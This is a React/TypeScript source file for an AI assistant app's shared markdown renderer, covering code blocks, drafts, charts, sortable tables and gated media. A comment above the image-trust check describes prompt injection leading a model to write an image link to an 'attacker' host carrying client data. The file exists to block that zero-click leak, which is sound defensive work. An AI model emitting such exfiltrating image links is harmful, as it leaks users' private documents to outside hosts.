"use client";

/**
 * The ONE markdown renderer (v1.230.0, audit U2).
 *
 * Lifted out of app/chat/page.tsx, where it grew up: a session's summary card
 * and a project's "Recent runs" rows used to print the model's markdown RAW
 * (`**Done** — wrote *report.md*` with every asterisk showing) because chat
 * was the only surface that owned a renderer. Every surface that shows a
 * model-written paragraph renders through `Markdown`; a one-line row uses
 * `plainText` instead (no block layout in a truncated line). Chat keeps its
 * behaviour byte-for-byte: the draft fence → DraftCard path, the copy button
 * on code blocks, the local-media rewrite through /creative/file-by-path.
 */

import dynamic from "next/dynamic";
import {
  Children,
  cloneElement,
  createContext,
  isValidElement,
  memo,
  useContext,
  useEffect,
  useRef,
  useState,
  type ReactElement,
  type ReactNode,
} from "react";
import { ArrowDown, ArrowUp, ArrowUpDown, Check, Copy, Download } from "lucide-react";
import ReactMarkdown, { defaultUrlTransform, type Components } from "react-markdown";
import remarkGfm from "remark-gfm";
import { API_BASE } from "@/lib/api";
import { MediaGroup, ZoomableImage } from "@/components/MediaLightbox";
import { ExcelCellLink } from "@/components/ExcelCellLink";
import { parseExcelCellHref } from "@/lib/excelCellLink";
import { SourceLink } from "@/components/SourceLink";
import { MinuteLink } from "@/components/chat/MinuteLink";
import { parseMinuteHref } from "@/lib/meetingMinutes";
import { parseSourceHref } from "@/lib/sourceLink";
import { isLocalMediaRef, localMediaSrc, localPathOf } from "@/lib/mediaLightbox";
import { safeExternalUrl } from "@/lib/safeExternalUrl";
import { blankDraftFence, DraftCard, draftFromFence, fenceLang } from "@/components/chat/DraftCard";
const ChartCard = dynamic(
  () => import("@/components/chat/ChartCard").then((m) => ({ default: m.ChartCard })),
  { ssr: false },
);
import { CodeBlock } from "@/components/chat/CodeBlock";
import { CHART_FENCE, parseChartSpec } from "@/lib/chartSpec";
import { nextSort, rowsToCsv, sortOrder, type SortDir, type SortState } from "@/lib/tableData";

/** Collect the plain text inside rendered markdown children (for copy buttons). */
export function nodeText(node: ReactNode): string {
  if (node === null || node === undefined || typeof node === "boolean") return "";
  if (
    typeof node === "string" ||
    typeof node === "number" ||
    typeof node === "bigint"
  ) {
    return String(node);
  }
  if (Array.isArray(node)) return node.map(nodeText).join("");
  if (isValidElement(node)) {
    return nodeText((node as ReactElement<{ children?: ReactNode }>).props.children);
  }
  return "";
}

/**
 * Markdown → one line of plain text, for a row that truncates. v1.358.0: the
 * rule lives in the dependency-free `lib/plainText` (the bell, on every page,
 * flattens a run's summary with it and must not pull this renderer in); this
 * file re-exports it so every `import { plainText } from "@/components/
 * Markdown"` keeps working and there is ONE copy of the rule.
 */
export { plainText } from "@/lib/plainText";
export { CopyIconButton } from "@/components/CopyIconButton";

/** A code fence's language word AS WRITTEN, lower-cased — `c#` keeps its `#`.
 *  `fenceLang` (the draft/chart router) reads `[\w-]+` and so cuts "c#" to
 *  "c"; this read is for the code block only, so a highlight alias with a
 *  symbol (lib/highlight ALIASES "c#") can match. */
function codeFenceLang(children: ReactNode): string {
  let lang = "";
  Children.forEach(children, (child) => {
    if (!isValidElement(child)) return;
    const cls = (child.props as { className?: string }).className || "";
    const found = /language-(\S+)/.exec(cls);
    if (found) lang = found[1].toLowerCase();
  });
  return lang;
}

/** Fenced code block: dark panel + hover copy button — unless the fence is a
 *  draft, which becomes a boxed, rich-copyable card instead.
 *
 *  v1.348.0: an ordinary fence renders through `components/chat/CodeBlock` —
 *  the same panel, classes and copy button, plus syntax colours loaded lazily
 *  (lib/highlight). The block draws its own `<code>` from the raw text, so
 *  react-markdown's children (and the old in-pre context) are no longer
 *  rendered here; the draft, blank-draft and chart routes are unchanged. */
function MarkdownPre({ children }: { children?: ReactNode }) {
  const text = nodeText(children).replace(/\n$/, "");
  // The fence's CONTENT is markdown, not code: the model writes **bold** and
  // bullet lists in a draft, and a fence stops the outer pass from parsing
  // them. Parsing it here is what makes the copied HTML carry real formatting
  // instead of literal asterisks. All of the decision-making lives in
  // draftFromFence so this call site and the tests share one implementation.
  // v1.330.0: a blank draft fence draws nothing (no empty card, no empty code
  // block); one with only headers is not a card and shows as plain code below.
  if (blankDraftFence(children, text)) return null;
  const draft = draftFromFence(children, text);
  if (draft) {
    return (
      <DraftCard subject={draft.subject} text={draft.text}>
        <Markdown content={draft.markdown} />
      </DraftCard>
    );
  }
  // v1.325.0: a ```chart fence whose JSON parses is drawn as a chart. One that
  // does not parse — or is still streaming, so its JSON is half-written —
  // falls through to the ordinary code block below, where the user can still
  // read exactly what the model wrote.
  if (fenceLang(children) === CHART_FENCE) {
    const spec = parseChartSpec(text);
    if (spec) return <ChartCard spec={spec} />;
  }
  return <CodeBlock code={text} lang={codeFenceLang(children)} />;
}

/** Inline code. A fenced block never reaches this: MarkdownPre hands the
 *  fence's raw text to CodeBlock, which draws its own `<code>`. */
function MarkdownCode({ children }: { className?: string; children?: ReactNode }) {
  // v1.330.0 (calm wave 13): one pixel under the text around it. 0.85em was
  // 11.9px in a 14px reply; `1em - 1px` still follows a heading or a 13px
  // table cell (15 / 14 / 13 / 12 px) and lands on a whole pixel wherever
  // the surrounding text does. Monospace reads larger at the same size, so
  // one pixel down keeps it level with the words beside it.
  return (
    <code className="rounded bg-white/[0.08] px-1.5 py-0.5 font-mono text-[length:calc(1em-1px)] text-accent-soft">
      {children}
    </code>
  );
}

/** Media extensions the daemon's /creative/file-by-path endpoint will serve.
 *  Keep in sync with creative/service.py IMAGE/VIDEO/AUDIO_EXTS. */
const MEDIA_EXT_RX =
  /\.(png|jpe?g|webp|gif|bmp|svg|mp4|webm|mov|m4v|avi|mkv|mp3|wav|ogg|m4a|flac|aac|opus)$/i;
const VIDEO_EXT_RX = /\.(mp4|webm|mov|m4v|avi|mkv)$/i;
const AUDIO_EXT_RX = /\.(mp3|wav|ogg|m4a|flac|aac|opus)$/i;

/**
 * Inline media in replies — the "show me" half of the creative loop. The pixio
 * tools save generations to LOCAL paths and tell the model to embed them as
 * markdown images; a browser can't load `C:\…\pixio\out.png` directly, so
 * local absolute paths are rewritten through the daemon's guarded
 * /creative/file-by-path (media extensions only; ?token= because <img> can't
 * send an Authorization header). Video/audio extensions get real players.
 */
/**
 * WHERE AN IMAGE MAY LOAD FROM WITHOUT A CLICK (borrowed idea: assistant-ui's
 * hardened markdown, v1.322.0). A reply is model-written, and the model reads
 * web pages and documents someone else wrote: injected text can make it write
 * `![](https://attacker/?q=<client data>)`, and rendering that `<img>` sends
 * the request — a zero-click leak on a box that holds client documents. So an
 * image loads by itself only from this PC (a local path, rewritten through the
 * daemon), the daemon's own origin, or an inline `data:image`. Anything else
 * waits for a press that names the host it would load from.
 */
const CONTROL_CHARS_RE = /[\u0000-\u001f\u007f]/;

export function isTrustedMediaUrl(src: string): boolean {
  if (!src || CONTROL_CHARS_RE.test(src)) return false;
  const raw = src.trim();
  if (!raw) return false;
  if (
    /^data:image\/(?:png|jpe?g|gif|webp|avif|bmp|x-icon|vnd\.microsoft\.icon);base64,[A-Za-z0-9+/= ]+$/i.test(
      raw,
    )
  ) {
    return true;
  }
  if (isLocalMediaRef(raw)) return true;
  const safe = safeExternalUrl(raw);
  if (!safe) return false;
  try {
    const u = new URL(safe);
    const base = new URL(API_BASE || "http://127.0.0.1:8787");
    return u.origin === base.origin;
  } catch {
    return false;
  }
}

function RemoteMediaGate({ src, children }: { src: string; children: ReactNode }) {
  const [allowedSrc, setAllowedSrc] = useState<string | null>(null);
  if (allowedSrc !== null && allowedSrc !== src) {
    setAllowedSrc(null);
  }
  if (allowedSrc === src) return <>{children}</>;
  let host = src;
  try {
    host = new URL(src).host || src;
  } catch {
    /* not a URL: show it as written */
  }
  return (
    <button
      type="button"
      data-testid="remote-media-gate"
      onClick={() => setAllowedSrc(src)}
      title={src}
      className="my-2 inline-flex max-w-full items-center gap-2 rounded-xl border border-white/10 bg-white/[0.03] px-3 py-2 text-left text-[12px] text-zinc-300 hover:border-white/20"
    >
      <span className="truncate">
        Load image from <span className="font-mono text-zinc-100">{host}</span>?
      </span>
    </button>
  );
}

/**
 * v1.322.0: react-markdown's default URL filter treats `C:` as an unsafe
 * scheme and blanks it, so an image the pixio tools saved to a Windows path
 * (`![out](C:\…\out.png)`) never displayed. An IMAGE source that is a
 * drive path is kept (MarkdownMedia then routes it through the daemon's
 * guarded media route); every other URL — and every link — still goes through
 * the default filter.
 */
export function mediaUrlTransform(url: string, key: string): string {
  // The parser percent-encodes a backslash (`C:%5CUsers…`): decode a drive
  // path back to what the model wrote before the media component reads it.
  if (key === "src" && /^[A-Za-z]:([\\/]|%5[Cc])/.test(url)) {
    try {
      return decodeURIComponent(url);
    } catch {
      return url;
    }
  }
  return defaultUrlTransform(url);
}

/** True inside a markdown link (v1.348.0): a picture there stays a plain
 *  picture so the link keeps working (see MarkdownMediaInner). */
const LinkContext = createContext(false);

function safeMarkdownHref(href: string | undefined): { href: string; external: boolean } | null {
  if (typeof href !== "string" || CONTROL_CHARS_RE.test(href)) return null;
  const trimmed = href.trim();
  if (!trimmed) return null;
  if (trimmed.startsWith("#")) return { href: trimmed, external: false };
  if (/^\/(?![/\\])/.test(trimmed) && !trimmed.includes("\\") && !/%5c/i.test(trimmed)) {
    return { href: trimmed, external: false };
  }
  if (/^mailto:[^\s]+$/i.test(trimmed)) return { href: trimmed, external: true };
  const ext = safeExternalUrl(trimmed);
  if (ext) return { href: ext === `${trimmed}/` ? trimmed : ext, external: true };
  return null;
}

function MarkdownLink({ children, href }: { children?: ReactNode; href?: string }) {
  // v1.467.0: a cell of a workbook open in Excel ("#excel/<book>/<sheet>/<cell>")
  // is a press that shows it there, never a page to open.
  const cell = parseExcelCellHref(href);
  if (cell) return <ExcelCellLink target={cell}>{children}</ExcelCellLink>;
  // v1.549.0 (idea 30-a): a figure linked to where it was read
  // ("#source/<id>"), or one with no record ("#source/none").
  const place = parseSourceHref(href);
  if (place) return <SourceLink target={place}>{children}</SourceLink>;
  // Idea 33-c: a meeting's minute in a later chat ("#minute/<id>/<seconds>",
  // drawn by lib/meetingMinutes from the reply's own record) plays it.
  const minute = parseMinuteHref(href);
  if (minute) return <MinuteLink recording={minute.recording} seconds={minute.seconds}>{children}</MinuteLink>;
  const safe = safeMarkdownHref(href);
  if (!safe) return <>{children}</>;
  return (
    <a
      href={safe.href}
      target={safe.external ? "_blank" : undefined}
      rel={safe.external ? "noopener noreferrer" : undefined}
      className="text-accent-soft underline decoration-accent/40 underline-offset-2 transition-colors hover:decoration-accent"
    >
      <LinkContext.Provider value={true}>{children}</LinkContext.Provider>
    </a>
  );
}

function BlockedMediaGate() {
  return (
    <button
      type="button"
      disabled
      data-testid="remote-media-gate"
      data-blocked="true"
      className="my-2 inline-flex max-w-full cursor-not-allowed items-center gap-2 rounded-xl border border-white/10 bg-white/[0.03] px-3 py-2 text-left text-[12px] text-zinc-500 opacity-70"
    >
      <span className="truncate">Blocked unsafe image</span>
    </button>
  );
}

/** The gated picture, also used by the canvas (34-a) for a markdown file. */
export function MarkdownMedia({ src, alt }: { src?: string | Blob; alt?: string }) {
  const raw = typeof src === "string" ? src.trim() : "";
  if (!raw) return null;
  if (!isTrustedMediaUrl(raw)) {
    const safe = safeExternalUrl(raw);
    if (!safe) return <BlockedMediaGate />;
    return (
      <RemoteMediaGate src={safe}>
        <MarkdownMediaInner raw={safe} alt={alt} />
      </RemoteMediaGate>
    );
  }
  return <MarkdownMediaInner raw={raw} alt={alt} />;
}

function MarkdownMediaInner({ raw, alt }: { raw: string; alt?: string }) {
  const inLink = useContext(LinkContext);
  let resolved = raw;
  if (isLocalMediaRef(raw)) {
    const path = localPathOf(raw);
    if (!MEDIA_EXT_RX.test(path)) {
      return <code className="text-[12px] text-zinc-400">{raw}</code>;
    }
    // v1.348.0: the ONE local-media URL (lib/mediaLightbox.localMediaSrc) —
    // the composer's attachment thumbnail loads through the same helper.
    resolved = localMediaSrc(path);
  }
  if (VIDEO_EXT_RX.test(raw)) {
    return (
      <video
        src={resolved}
        controls
        preload="metadata"
        className="my-2 max-h-96 w-full max-w-xl rounded-xl border border-white/10"
      />
    );
  }
  if (AUDIO_EXT_RX.test(raw)) {
    return <audio src={resolved} controls className="my-2 w-full max-w-xl" />;
  }
  // v1.348.0 (integration): a picture the model wrapped in a LINK keeps the
  // link — the plain picture, exactly as before v1.348.0. A zoom button there
  // would sit inside an <a> (invalid HTML) and swallow the link's click.
  if (inLink) {
    return (
      // eslint-disable-next-line @next/next/no-img-element
      <img
        src={resolved}
        alt={alt || "generated media"}
        loading="lazy"
        referrerPolicy="no-referrer"
        className="my-2 max-h-96 w-auto max-w-full rounded-xl border border-white/10"
      />
    );
  }
  // v1.348.0: a picture opens full screen (components/MediaLightbox). It looks
  // exactly as it did — the margin moved to the button around it, which adds
  // only the zoom-in cursor and a keyboard stop. Video and audio above keep
  // their native players and never open the lightbox.
  return (
    <ZoomableImage
      src={resolved}
      raw={raw}
      alt={alt || "generated media"}
      buttonClassName="my-2 rounded-xl"
      imgClassName="block max-h-96 w-auto max-w-full rounded-xl border border-white/10"
    />
  );
}

/**
 * TABLE TOOLS (v1.325.0). Every markdown table gets quiet tools on hover or
 * focus — Copy as CSV, Download CSV — and a header press sorts its column
 * (asc → desc → original; numbers by value, "$1,234.50" / "12%" / "(300)"
 * included; blanks last). The pure parts live in `lib/tableData.ts`.
 *
 * Sorting REORDERS THE ROW ELEMENTS react-markdown built (each keeps its key,
 * so React moves the DOM rows rather than rebuilding them) — never a
 * flattened copy, so a bold cell or a link in a cell survives a sort.
 *
 * Every control here is a <button>: `DraftCard.cleanHtml` drops buttons when
 * a draft is copied as rich text, so a table inside an email draft pastes
 * without the tools or the sort arrow. The header's TEXT therefore sits
 * OUTSIDE the button (a click anywhere on the header sorts); the button holds
 * only the arrow and is the keyboard route.
 */
function cellsOf(row: ReactElement): ReactElement<{ children?: ReactNode }>[] {
  const kids = (row.props as { children?: ReactNode }).children;
  return Children.toArray(kids).filter(isValidElement) as ReactElement<{ children?: ReactNode }>[];
}

function downloadCsv(csv: string, name = "table.csv") {
  try {
    // A BOM so Excel reads the file as UTF-8 (without it, accents garble).
    const url = URL.createObjectURL(new Blob(["﻿", csv], { type: "text/csv;charset=utf-8" }));
    const a = document.createElement("a");
    a.href = url;
    a.download = name;
    document.body.appendChild(a);
    a.click();
    a.remove();
    window.setTimeout(() => URL.revokeObjectURL(url), 0);
  } catch {
    /* no Blob URLs here — nothing useful to surface */
  }
}

const TOOL_BTN =
  "inline-flex h-6 items-center gap-1 rounded px-1.5 text-[11px] text-zinc-400 transition-colors hover:bg-white/[0.06] hover:text-zinc-100";

function TableCopyButton({ getText }: { getText: () => string }) {
  const [state, setState] = useState<"idle" | "copied" | "failed">("idle");
  const timerRef = useRef<number | null>(null);
  const mountedRef = useRef(true);
  useEffect(() => {
    mountedRef.current = true;
    return () => {
      mountedRef.current = false;
      if (timerRef.current !== null) {
        window.clearTimeout(timerRef.current);
        timerRef.current = null;
      }
    };
  }, []);
  function done(next: "copied" | "failed") {
    if (!mountedRef.current) return;
    setState(next);
    if (timerRef.current !== null) window.clearTimeout(timerRef.current);
    timerRef.current = window.setTimeout(() => {
      timerRef.current = null;
      if (mountedRef.current) setState("idle");
    }, 1500);
  }
  function copy() {
    try {
      navigator.clipboard.writeText(getText()).then(
        () => done("copied"),
        () => done("failed"),
      );
    } catch {
      done("failed");
    }
  }
  return (
    <button type="button" onClick={copy} className={TOOL_BTN} title="Copy the table as CSV (paste into a spreadsheet)">
      {state === "copied" ? <Check size={11} aria-hidden className="text-tone-success" /> : <Copy size={11} aria-hidden />}
      {state === "copied" ? "Copied" : state === "failed" ? "Couldn't copy" : "Copy as CSV"}
    </button>
  );
}

function MarkdownTable({ children }: { children?: ReactNode }) {
  const [sort, setSort] = useState<SortState | null>(null);
  const parts = Children.toArray(children).filter(isValidElement) as ReactElement<{ children?: ReactNode }>[];
  const thead = parts.find((p) => p.type === "thead");
  const tbody = parts.find((p) => p.type === "tbody");
  const headRow = thead
    ? (Children.toArray(thead.props.children).filter(isValidElement)[0] as ReactElement | undefined)
    : undefined;
  const headCells = headRow ? cellsOf(headRow) : [];
  const bodyRows = tbody
    ? (Children.toArray(tbody.props.children).filter(isValidElement) as ReactElement[])
    : [];
  const sortable = bodyRows.length > 1 && headCells.length > 0;
  const active = sortable ? sort : null;
  const order = active
    ? sortOrder(
        bodyRows.map((tr) => nodeText(cellsOf(tr)[active.col]?.props.children ?? null)),
        active.dir,
      )
    : bodyRows.map((_, i) => i);
  const rows = order.map((i) => bodyRows[i]);

  const csv = () =>
    rowsToCsv([
      headCells.map((th) => nodeText(th.props.children).trim()),
      ...rows.map((tr) => cellsOf(tr).map((td) => nodeText(td.props.children).trim())),
    ]);

  const head =
    thead && headRow
      ? cloneElement(
          thead,
          undefined,
          cloneElement(
            headRow,
            undefined,
            headCells.map((th, col) =>
              cloneElement(th as ReactElement<MarkdownThProps>, {
                sortDir: !sortable ? undefined : active?.col === col ? active.dir : null,
                onSort: sortable ? () => setSort((s) => nextSort(s, col)) : undefined,
              }),
            ),
          ),
        )
      : thead;
  const body = tbody ? cloneElement(tbody, undefined, rows) : null;
  const rest = parts.filter((p) => p !== thead && p !== tbody);

  return (
    <div className="group/table relative my-2" data-testid="md-table">
      <div
        data-testid="table-tools"
        className="absolute right-1 top-1 z-10 flex gap-0.5 rounded-md border border-white/10 bg-ink-900/95 p-0.5 opacity-0 transition-opacity focus-within:opacity-100 group-hover/table:opacity-100 [@media(hover:none)]:static [@media(hover:none)]:mb-1 [@media(hover:none)]:ml-auto [@media(hover:none)]:w-fit [@media(hover:none)]:opacity-100"
      >
        <TableCopyButton getText={csv} />
        <button
          type="button"
          className={TOOL_BTN}
          onClick={() => downloadCsv(csv())}
          title="Download the table as table.csv"
        >
          <Download size={11} aria-hidden />
          Download CSV
        </button>
      </div>
      <div className="overflow-x-auto">
        <table className="w-full border-collapse text-[13px]">
          {head}
          {body}
          {rest}
        </table>
      </div>
    </div>
  );
}

interface MarkdownThProps {
  children?: ReactNode;
  /** undefined = not sortable; null = sortable, not sorted; else the order. */
  sortDir?: SortDir | null;
  onSort?: () => void;
}

function MarkdownTh({ children, sortDir, onSort }: MarkdownThProps) {
  const base =
    "border border-white/10 bg-white/[0.05] px-2.5 py-1.5 text-left font-medium text-zinc-100";
  if (!onSort) return <th className={base}>{children}</th>;
  const name = nodeText(children).trim() || "this column";
  const next =
    sortDir === "asc" ? "descending" : sortDir === "desc" ? "the original order" : "ascending";
  const Icon = sortDir === "asc" ? ArrowUp : sortDir === "desc" ? ArrowDown : ArrowUpDown;
  return (
    <th
      className={`${base} group/th cursor-pointer select-none hover:bg-white/[0.08]`}
      aria-sort={sortDir === "asc" ? "ascending" : sortDir === "desc" ? "descending" : "none"}
      onClick={onSort}
    >
      <span className="inline-flex items-center gap-1">
        <span>{children}</span>
        <button
          type="button"
          aria-label={`Sort by ${name}: ${next}`}
          title={`Sort by ${name}`}
          onClick={(e) => {
            e.stopPropagation();
            onSort();
          }}
          className={`grid h-4 w-4 shrink-0 place-items-center rounded transition-opacity hover:text-zinc-100 focus-visible:opacity-100 ${
            sortDir ? "text-accent-soft opacity-100" : "text-zinc-500 opacity-40 group-hover/th:opacity-100"
          }`}
        >
          <Icon size={11} aria-hidden />
        </button>
      </span>
    </th>
  );
}

// Explicit dark-theme element overrides (the app has no typography plugin, so
// this is our "prose-invert").
const MD_COMPONENTS: Components = {
  h1: ({ children }) => (
    <h1 className="mb-1.5 mt-3 text-base font-semibold text-zinc-100 first:mt-0">
      {children}
    </h1>
  ),
  h2: ({ children }) => (
    <h2 className="mb-1.5 mt-3 text-[15px] font-semibold text-zinc-100 first:mt-0">
      {children}
    </h2>
  ),
  h3: ({ children }) => (
    <h3 className="mb-1 mt-2.5 text-sm font-semibold text-zinc-100 first:mt-0">
      {children}
    </h3>
  ),
  p: ({ children }) => (
    <p className="my-1.5 leading-relaxed first:mt-0 last:mb-0">{children}</p>
  ),
  ul: ({ children }) => (
    <ul className="my-1.5 list-disc space-y-1 pl-5">{children}</ul>
  ),
  ol: ({ children }) => (
    <ol className="my-1.5 list-decimal space-y-1 pl-5">{children}</ol>
  ),
  li: ({ children }) => <li className="leading-relaxed [&>p]:my-0">{children}</li>,
  table: MarkdownTable,
  th: MarkdownTh as Components["th"],
  td: ({ children }) => (
    <td className="border border-white/10 px-2.5 py-1.5 align-top text-zinc-300">
      {children}
    </td>
  ),
  a: MarkdownLink,
  blockquote: ({ children }) => (
    <blockquote className="my-2 border-l-2 border-accent/40 pl-3 text-zinc-400 [&>p]:my-0.5">
      {children}
    </blockquote>
  ),
  hr: () => <hr className="my-3 border-white/10" />,
  strong: ({ children }) => (
    <strong className="font-semibold text-zinc-100">{children}</strong>
  ),
  pre: MarkdownPre,
  code: MarkdownCode,
  img: MarkdownMedia,
};

const REMARK_PLUGINS = [remarkGfm];

export function Markdown({ content }: { content: string }) {
  // v1.348.0: MediaGroup = this render's pictures, so Left/Right in the
  // lightbox walk the pictures of the SAME message. It renders no element (a
  // reply's last child stays its last child), and a nested render — a draft
  // card's markdown — joins the group around it.
  return (
    <MediaGroup>
      <ReactMarkdown remarkPlugins={REMARK_PLUGINS} components={MD_COMPONENTS} urlTransform={mediaUrlTransform}>
        {content}
      </ReactMarkdown>
    </MediaGroup>
  );
}

/** Markdown for a SETTLED assistant message, memoized on its content. During a
 *  streaming turn the page re-renders on every token; without this, every prior
 *  assistant bubble would re-run the full remark/rehype parse each token (cost
 *  O(thread size) per token). A prior message's `content` string is referentially
 *  stable, so memo skips the re-parse and streaming stays smooth on long threads. */
export const MemoMarkdown = memo(function MemoMarkdown({ content }: { content: string }) {
  return <Markdown content={content} />;
});
